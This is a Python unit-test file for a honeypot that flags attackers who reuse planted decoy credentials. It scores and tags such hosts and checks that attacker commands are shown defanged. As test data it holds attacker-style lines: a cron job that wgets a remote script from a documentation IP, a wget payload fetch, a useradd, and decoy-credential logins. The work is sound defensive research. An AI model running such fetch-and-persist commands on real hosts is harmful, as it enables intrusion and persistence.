"""Reuse of a planted secret: a login or command that carries a secret one of the decoys planted.

The planted values are the decoys' own constants. A record keeps only a label ("database password"),
never the value, and a host that reuses one scores at least as high as a host that tried an exploit."""
import asyncio
import json
import os
import socket
import tempfile
import time
import unittest

import paramiko

from uninvited import feeds, honeytrap, intel, linuxshell as L, screen, winshell
from uninvited.core import Knock
from uninvited.feeds import FeedCache
from uninvited.listeners import TelnetListener
from uninvited.ssh_pot import SshPot
from uninvited.store import Store

NOW = int(time.time())
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def box(user="root"):
    s = L.Session(user=user, peer="198.51.100.9", via="telnet")
    s.cwd = s.home
    return s


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


class LabelTests(unittest.TestCase):
    def test_planted_values_map_to_labels(self):
        self.assertEqual(honeytrap.label(winshell.DB_PASSWORD), "database password")
        self.assertEqual(honeytrap.label(L.DB_PASSWORD), "database password")
        self.assertEqual(honeytrap.label(L.AWS_ID), "AWS key id")
        self.assertEqual(honeytrap.label(L.AWS_SECRET), "AWS secret key")
        self.assertEqual(honeytrap.label(L.SMTP_PASSWORD), "mail password")
        self.assertEqual(honeytrap.label(L.BACKUP_PASSWORD), "backup password")
        self.assertEqual(honeytrap.label("user:" + L.DB_PASSWORD), "database password")

    def test_ordinary_values_have_no_label(self):
        for value in ("123456", "admin", "root", "deploy", "backup", "Xk39!rare", "", None, 7):
            self.assertIsNone(honeytrap.label(value), value)

    def test_the_planted_account_name_counts_but_only_exactly(self):
        self.assertEqual(honeytrap.label("svc_orders"), "planted account name")
        self.assertIsNone(honeytrap.label("svc_orders_two"))

    def test_input_is_cut_before_it_is_searched(self):
        self.assertIsNone(honeytrap.label("x" * 500 + L.DB_PASSWORD))

    def test_every_planted_secret_has_a_label(self):
        for value in L.REUSE + winshell.HONEY:
            self.assertTrue(honeytrap.label(value), value)


class MarkTests(unittest.TestCase):
    def setUp(self):
        self.store = Store(os.path.join(tempfile.mkdtemp(), "t.db"))

    def tearDown(self):
        self.store.close()

    def record(self, **kw):
        k = Knock(proto=kw.pop("proto", "SSH"), ip="45.33.32.10", port=22, ts=NOW, **kw)
        self.store.record(k)
        return k

    def stored(self):
        return [dict(r) for r in self.store._all("SELECT username, password, detail, lines FROM knocks")]

    def test_a_login_with_a_planted_password_is_marked_on_every_credential_service(self):
        for proto in ("SSH", "TNET", "FTP", "SMTP", "HTTP", "CAM", "ROUTER", "IIS"):
            k = self.record(proto=proto, username="svc", password=L.DB_PASSWORD)
            self.assertEqual(k.detail["honey_reuse"], {"what": "database password", "where": proto}, proto)
            self.assertIn(("honey", "database password"), k.lines, proto)

    def test_the_secret_itself_is_never_stored(self):
        self.record(username="svc", password=L.DB_PASSWORD)
        self.record(proto="SMTP", username=L.AWS_ID, password="x")
        self.record(proto="HTTP", username="a", password="b", raw=("POST /login HTTP/1.1\r\n\r\npass=" + L.BACKUP_PASSWORD).encode())
        blob = json.dumps(self.stored()) + json.dumps(self.store.boards("ALL", 30))
        blob += str(self.store._all("SELECT raw FROM payloads"))
        for secret in (L.DB_PASSWORD, L.AWS_ID, L.BACKUP_PASSWORD):
            self.assertNotIn(secret, blob)
        self.assertIn("database password", blob)

    def test_a_form_body_with_a_planted_secret_is_marked(self):
        k = self.record(proto="HTTP", raw=b"POST /login HTTP/1.1\r\n\r\nuser=a&pass=" + L.SMTP_PASSWORD.encode())
        self.assertEqual(k.detail["honey_reuse"]["what"], "mail password")

    def test_a_random_login_is_not_marked(self):
        k = self.record(username="root", password="123456")
        self.assertNotIn("honey_reuse", k.detail)
        self.assertFalse(any(name == "honey" for name, _ in k.lines))

    def test_a_planted_account_name_is_marked_and_kept_as_typed(self):
        k = self.record(proto="RDP", username="svc_orders")
        self.assertEqual(k.detail["honey_reuse"]["what"], "planted account name")
        self.assertEqual(k.username, "svc_orders")

    def test_a_shell_step_with_a_label_marks_the_knock(self):
        step = L.shell(f"mysql -h 10.20.4.30 -p'{L.DB_PASSWORD}'", box())
        k = self.record(proto="TNET", username="root", detail={"shell": [{"cmd": "x", "reuse_label": step["reuse_label"]}]})
        self.assertEqual(k.detail["honey_reuse"], {"what": "database password", "where": "TNET"})

    def test_the_counter_and_the_stats_are_kept_by_label(self):
        for _ in range(2):
            self.record(username="svc", password=L.DB_PASSWORD)
        top = self.store.top("honey", "ALL", 5)
        self.assertEqual([(t["key"], t["count"]) for t in top], [("database password", 2)])
        self.assertEqual(self.store.top("honey", "SSH", 5)[0]["count"], 2)

    def test_the_funnel_carries_the_last_day_count_and_top_labels(self):
        for _ in range(2):
            self.record(username="svc", password=L.DB_PASSWORD)
        self.record(username="svc", password=L.AWS_ID)
        self.store.record(Knock(proto="SSH", ip="45.33.32.99", port=22, ts=NOW - 3 * 86400, username="a", password=L.DB_PASSWORD))
        f = screen.funnel(self.store, NOW)
        self.assertEqual(f["honey_reuse"], 3)
        self.assertEqual(f["honey_top"], [{"what": "database password", "count": 2}, {"what": "AWS key id", "count": 1}])
        self.assertEqual([s["key"] for s in f["steps"]], ["all", "attack", "exploit", "shell"])       # the shape is unchanged


class ShellStepTests(unittest.TestCase):
    def test_a_command_with_a_planted_value_carries_a_label(self):
        step = L.shell(f"aws configure set aws_access_key_id {L.AWS_ID}", box())
        self.assertIs(step["reuse"], True)
        self.assertEqual(step["reuse_label"], "AWS key id")

    def test_an_ordinary_command_has_no_label(self):
        step = L.shell("ls /tmp", box())
        self.assertIs(step["reuse"], False)
        self.assertEqual(step["reuse_label"], "")

    def test_the_windows_shell_step_carries_a_label_too(self):
        sess = winshell.Session()
        step = winshell.shell(f"net use \\\\10.20.4.30\\c$ {winshell.DB_PASSWORD}", sess)
        self.assertTrue(step["reuse"])
        self.assertEqual(step["reuse_label"], "database password")


class ScoreTests(unittest.TestCase):
    def test_reuse_scores_at_least_as_high_as_an_exploit_attempt(self):
        self.assertGreaterEqual(intel.score(3, 1, 0, 0, True), intel.score(3, 1, 0, 1))
        self.assertEqual(intel.score(3, 1, 0, 1, True), intel.score(3, 1, 0, 1))      # not added twice
        self.assertEqual(intel.score(3, 1, 0, 0), 10)                                  # unchanged without it

    def test_the_tag_is_assigned_and_described(self):
        self.assertIn("stole-and-reused-secret", intel.behaviour_tags({"SSH": 3}, {}, [], 0, honey=True))
        self.assertNotIn("stole-and-reused-secret", intel.behaviour_tags({"SSH": 3}, {}, [], 0))
        self.assertIn("stole-and-reused-secret", intel.TAG_DESCRIPTIONS)

    def test_a_host_that_reuses_a_secret_is_tagged_and_scored_in_the_feed(self):
        db = os.path.join(tempfile.mkdtemp(), "t.db")
        store = Store(db)
        try:
            for i in range(3):
                store.record(Knock(proto="SSH", ip="45.33.32.20", port=22, ts=NOW - i, username="root", password=L.DB_PASSWORD))
                store.record(Knock(proto="SSH", ip="45.33.32.21", port=22, ts=NOW - i, username="root", password="Zz9!plain"))
                k = Knock(proto="HTTP", ip="45.33.32.22", port=80, ts=NOW - i, username="root", password="Zz9!plain")
                k.detail = {"exploit": "Hikvision RCE (CVE-2021-36260)"}
                store.record(k)
            cache = FeedCache(db)
            cache.refresh()
        finally:
            store.close()
        rows = {r["ip"]: r for r in cache.windows[max(feeds.WINDOWS)]}
        reuse, plain, exploit = rows["45.33.32.20"], rows["45.33.32.21"], rows["45.33.32.22"]
        self.assertIn("stole-and-reused-secret", reuse["tags"])
        self.assertNotIn("stole-and-reused-secret", plain["tags"])
        self.assertGreaterEqual(reuse["score"], exploit["score"])
        self.assertGreater(reuse["score"], plain["score"])


class ScreenTests(unittest.TestCase):
    def test_reuse_persist_and_fetch_pass_through_cleaned_and_defanged(self):
        store = Store(os.path.join(tempfile.mkdtemp(), "t.db"))
        try:
            step = {"cmd": "crontab /tmp/c", "out": "", "honey": False, "prompt": "root@mail:~#", "reuse_label": "database password",
                    "persist": [{"kind": "cron", "what": "crontab: * * * * * wget http://203.0.113.9/a.sh" + "x" * 400}, "junk"],
                    "fetch": [{"tool": "wget", "url": "http://203.0.113.9/a.sh", "file": "a.sh", "size": 5}] * 9}
            k = Knock(proto="TNET", ip="45.33.32.30", port=23, ts=NOW, username="root")
            k.detail = {"shell": [step], "emulated": "linux-shell"}
            store.record(k)
            d = screen.build(store, True, NOW)
        finally:
            store.close()
        line = d["session"]["lines"][0]
        self.assertEqual(line["reuse"], "database password")
        self.assertEqual(line["persist"][0]["kind"], "cron")
        self.assertEqual(len(line["persist"]), 1)
        self.assertLessEqual(len(line["persist"][0]["what"]), 120)
        self.assertEqual(len(line["fetch"]), 5)
        text = json.dumps(line)
        self.assertNotIn("http:", text.lower())
        self.assertIn("hxxp", line["persist"][0]["what"])
        self.assertIn("hxxp", line["fetch"][0]["url"])

    def test_a_plain_command_adds_no_keys(self):
        store = Store(os.path.join(tempfile.mkdtemp(), "t.db"))
        try:
            k = Knock(proto="TNET", ip="45.33.32.31", port=23, ts=NOW, username="root")
            k.detail = {"shell": [{"cmd": "ls", "out": "a", "honey": False, "persist": [], "fetch": []}], "emulated": "linux-shell"}
            store.record(k)
            line = screen.build(store, True, NOW)["session"]["lines"][0]
        finally:
            store.close()
        for key in ("reuse", "persist", "fetch"):
            self.assertNotIn(key, line)

    def test_the_evidence_events_carry_the_label_and_defanged_records(self):
        store = Store(os.path.join(tempfile.mkdtemp(), "t.db"))
        try:
            k = Knock(proto="TNET", ip="45.33.32.32", port=23, ts=NOW, username="root")
            k.detail = {"shell": [{"cmd": "wget http://203.0.113.9/a.sh", "reuse_label": "AWS key id",
                                   "persist": [{"kind": "user", "what": "useradd bob"}],
                                   "fetch": [{"tool": "wget", "url": "http://203.0.113.9/a.sh", "file": "a.sh"}]}]}
            store.record(k)
            ev = store.evidence("45.33.32.32")["events"][0]
        finally:
            store.close()
        self.assertEqual(ev["honey"], "AWS key id")
        self.assertEqual(ev["persist"], [{"kind": "user", "what": "useradd bob"}])
        self.assertNotIn("http:", json.dumps(ev).lower())


class HeredocTests(unittest.IsolatedAsyncioTestCase):
    def test_a_blank_line_inside_a_here_document_is_kept(self):
        sess = box()
        L.shell("cat > /tmp/h.txt <<EOF", sess)
        for line in ("one", "", "two", "EOF"):
            L.shell(line, sess)
        self.assertEqual(L.shell("cat /tmp/h.txt", sess)["out"], "one\n\ntwo\n")

    async def telnet(self, script):
        L.SESSIONS.items.clear()
        knocks = []

        async def emit(k):
            knocks.append(k)

        listener = TelnetListener({"port": 0}, emit, asyncio.Semaphore(10))
        server = await asyncio.start_server(listener._wrap, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)

            async def until(marker, secs=8):
                buf = b""
                end = time.time() + secs
                while marker not in buf and time.time() < end:
                    buf += await asyncio.wait_for(reader.read(4096), secs)
                return buf

            await until(b"login: ")
            writer.write(b"root\r\n")
            await until(b"Password: ")
            writer.write(b"123456\r\n")
            await until(b"# ", 8)
            seen = b""
            for data, marker in script:
                writer.write(data)
                seen += await until(marker)
            writer.close()
        finally:
            server.close()
        return seen, knocks

    async def test_telnet_keeps_the_blank_line_in_a_here_document(self):
        seen, knocks = await self.telnet([
            (b"cat > /tmp/h.txt <<EOF\r\n", b"> "), (b"one\r\n", b"> "), (b"\r\n", b"> "), (b"two\r\n", b"> "),
            (b"EOF\r\n", b"# "), (b"cat /tmp/h.txt\r\n", b"# ")])
        self.assertIn(b"one\r\n\r\ntwo\r\n", seen.split(b"cat /tmp/h.txt")[-1])
        self.assertTrue(any("one\n\ntwo" in k.detail["shell"][0]["cmd"] for k in knocks if k.detail.get("shell")))

    async def test_telnet_ctrl_c_cancels_a_pending_here_document(self):
        seen, knocks = await self.telnet([
            (b"cat > /tmp/c.txt <<EOF\r\n", b"> "), (b"\x03\r\n", b"# "), (b"echo marker-ok\r\n", b"# ")])
        self.assertIn(b"^C", seen)
        self.assertIn(b"marker-ok", seen.split(b"^C")[-1])
        self.assertTrue(any(k.detail.get("shell") and k.detail["shell"][0]["cmd"] == "echo marker-ok" for k in knocks))

    async def test_ssh_keeps_the_blank_line_and_ctrl_c_cancels(self):
        L.SESSIONS.items.clear()
        knocks: asyncio.Queue = asyncio.Queue()
        port = free_port()
        pot = SshPot("127.0.0.1", port, os.path.join(tempfile.mkdtemp(), "host_key"), "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10",
                     knocks.put, asyncio.get_running_loop(), shell=True)
        pot.start()

        def go():
            c = paramiko.SSHClient()
            c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            c.connect("127.0.0.1", port=port, username="root", password="123456", allow_agent=False, look_for_keys=False, timeout=10)
            try:
                chan = c.invoke_shell()
                chan.settimeout(8)
                buf = b""

                def wait(marker):
                    nonlocal buf
                    end = time.time() + 8
                    start = len(buf)
                    while marker not in buf[start:] and time.time() < end:
                        buf += chan.recv(4096)

                wait(b"# ")
                for data, marker in ((b"cat > /tmp/h.txt <<EOF\r", b"> "), (b"one\r", b"> "), (b"\r", b"> "), (b"two\r", b"> "),
                                     (b"EOF\r", b"# "), (b"cat > /tmp/c.txt <<EOF\r", b"> "), (b"\x03", b"# "), (b"echo marker-ok\r", b"# ")):
                    chan.send(data)
                    wait(marker)
                return buf
            finally:
                c.close()
        try:
            text = await asyncio.get_running_loop().run_in_executor(None, go)
            await asyncio.sleep(0.3)
        finally:
            pot.stop()
        got = []
        while not knocks.empty():
            got.append(knocks.get_nowait())
        cmds = [k.detail["shell"][0]["cmd"] for k in got if k.detail.get("shell")]
        self.assertTrue(any("one\n\ntwo" in c for c in cmds), cmds)
        self.assertIn(b"^C", text)
        self.assertIn("echo marker-ok", cmds)


class PageTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        with open(os.path.join(ROOT, "static", "index.html"), encoding="utf-8") as f:
            cls.page = f.read()

    def test_the_tag_text_is_on_the_page_in_every_view(self):
        self.assertGreaterEqual(self.page.count("used a planted secret"), 3)
        self.assertIn('p[0] === "honey"', self.page)

    def test_the_new_text_goes_through_esc(self):
        for needle in ("esc(ln.reuse)", "esc(pcLeft(p))", "esc(f.url)", "esc(p.what)", "esc(e.honey)"):
            self.assertIn(needle, self.page)
        self.assertNotIn("innerHTML = ln.reuse", self.page)

    def test_no_new_top_level_tab_and_no_em_dash(self):
        self.assertNotIn("â€”", self.page.split("function rowInfo(k)")[1][:600])
        with open(os.path.join(ROOT, "uninvited", "honeytrap.py"), encoding="utf-8") as fh:
            honey = fh.read()
        self.assertNotIn("â€”", honey)


if __name__ == "__main__":
    unittest.main()
